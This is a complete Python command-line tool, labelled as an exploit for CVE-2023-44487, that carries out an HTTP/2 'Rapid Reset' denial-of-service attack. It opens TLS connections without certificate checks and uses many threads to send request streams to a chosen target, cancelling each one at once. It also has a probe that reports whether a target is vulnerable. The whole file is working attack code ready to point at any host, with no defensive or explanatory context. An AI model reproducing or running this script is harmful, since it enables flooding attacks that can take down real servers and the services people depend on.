#!/usr/bin/env python3

import socket
import ssl
import random
import time
import sys
import argparse
import threading
from concurrent.futures import ThreadPoolExecutor

try:
    import h2.connection
    import h2.config
    import h2.events
    from h2.settings import SettingCodes, Settings
except ImportError:
    print("[!] ติดตั้ง h2: pip install h2")
    sys.exit(1)

class RapidResetExploit:
    def __init__(self, target, port=443, use_ssl=True, threads=10, streams_per_conn=100, total_requests=1000):
        self.target = target
        self.port = port
        self.use_ssl = use_ssl
        self.threads = threads
        self.streams_per_conn = streams_per_conn
        self.total_requests = total_requests
        self.sent = 0
        self.errors = 0
        self.lock = threading.Lock()
        self.running = True

    def create_connection(self):
        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(10)
        sock.connect((self.target, self.port))
        if self.use_ssl:
            context = ssl.create_default_context()
            context.check_hostname = False
            context.verify_mode = ssl.CERT_NONE
            sock = context.wrap_socket(sock, server_hostname=self.target)
        return sock

    def rapid_reset_worker(self):
        config = h2.config.H2Configuration(client_side=True)
        conn = h2.connection.H2Connection(config=config)
        sock = self.create_connection()
        conn.initiate_connection()
        sock.send(conn.data_to_send())

        stream_id = 1
        sent_in_conn = 0

        while self.running and sent_in_conn < self.streams_per_conn:
            try:
                headers = [
                    (':method', 'GET'),
                    (':path', '/'),
                    (':scheme', 'https' if self.use_ssl else 'http'),
                    (':authority', self.target),
                    ('user-agent', f'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'),
                    ('accept', '*/*'),
                ]
                conn.send_headers(stream_id, headers, end_stream=False)
                conn.reset_stream(stream_id)
                sock.send(conn.data_to_send())

                with self.lock:
                    self.sent += 1
                    sent_in_conn += 1
                    if self.sent % 100 == 0:
                        print(f"[*] Sent: {self.sent} requests")

                stream_id += 2
                time.sleep(random.uniform(0.001, 0.005))

            except Exception as e:
                with self.lock:
                    self.errors += 1
                break

        try:
            conn.close_connection()
            sock.send(conn.data_to_send())
            sock.close()
        except:
            pass

    def start(self):
        print(f"[*] Target: {self.target}:{self.port}")
        print(f"[*] SSL: {self.use_ssl}")
        print(f"[*] Threads: {self.threads}")
        print(f"[*] Streams per connection: {self.streams_per_conn}")
        print(f"[*] Total requests: {self.total_requests}")
        print("[*] Starting Rapid Reset attack...")

        with ThreadPoolExecutor(max_workers=self.threads) as executor:
            futures = []
            for _ in range(self.threads):
                futures.append(executor.submit(self.rapid_reset_worker))

            while self.running and self.sent < self.total_requests:
                time.sleep(0.1)

            self.running = False
            for f in futures:
                try:
                    f.result(timeout=5)
                except:
                    pass

        print(f"\n[*] Finished. Sent: {self.sent} | Errors: {self.errors}")

class RapidResetChecker:
    def __init__(self, target, port=443, use_ssl=True):
        self.target = target
        self.port = port
        self.use_ssl = use_ssl

    def check(self):
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(10)
            sock.connect((self.target, self.port))
            if self.use_ssl:
                context = ssl.create_default_context()
                context.check_hostname = False
                context.verify_mode = ssl.CERT_NONE
                sock = context.wrap_socket(sock, server_hostname=self.target)

            config = h2.config.H2Configuration(client_side=True)
            conn = h2.connection.H2Connection(config=config)
            conn.initiate_connection()
            sock.send(conn.data_to_send())

            headers = [
                (':method', 'GET'),
                (':path', '/'),
                (':scheme', 'https' if self.use_ssl else 'http'),
                (':authority', self.target),
            ]
            conn.send_headers(1, headers, end_stream=False)
            conn.reset_stream(1)
            sock.send(conn.data_to_send())

            data = sock.recv(65535)
            events = conn.receive_data(data)

            for event in events:
                if isinstance(event, h2.events.StreamReset):
                    return True
                if isinstance(event, h2.events.GoAwayReceived):
                    return False

            return False

        except Exception as e:
            print(f"[!] Error: {e}")
            return False

def main():
    parser = argparse.ArgumentParser(description='Rapid Reset Exploit - CVE-2023-44487')
    parser.add_argument('-t', '--target', required=True, help='Target hostname or IP')
    parser.add_argument('-p', '--port', type=int, default=443, help='Target port (default: 443)')
    parser.add_argument('--no-ssl', action='store_true', help='Disable SSL/TLS')
    parser.add_argument('--threads', type=int, default=10, help='Number of threads (default: 10)')
    parser.add_argument('--streams', type=int, default=100, help='Streams per connection (default: 100)')
    parser.add_argument('--requests', type=int, default=1000, help='Total requests (default: 1000)')
    parser.add_argument('--check', action='store_true', help='Check if target is vulnerable')
    args = parser.parse_args()

    if args.check:
        checker = RapidResetChecker(args.target, args.port, not args.no_ssl)
        vulnerable = checker.check()
        if vulnerable:
            print("[+] Target is VULNERABLE to Rapid Reset!")
        else:
            print("[-] Target is NOT vulnerable (or not HTTP/2)")
        return

    exploit = RapidResetExploit(
        target=args.target,
        port=args.port,
        use_ssl=not args.no_ssl,
        threads=args.threads,
        streams_per_conn=args.streams,
        total_requests=args.requests
    )
    exploit.start()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print("\n[!] Stopped by user")
        sys.exit(0)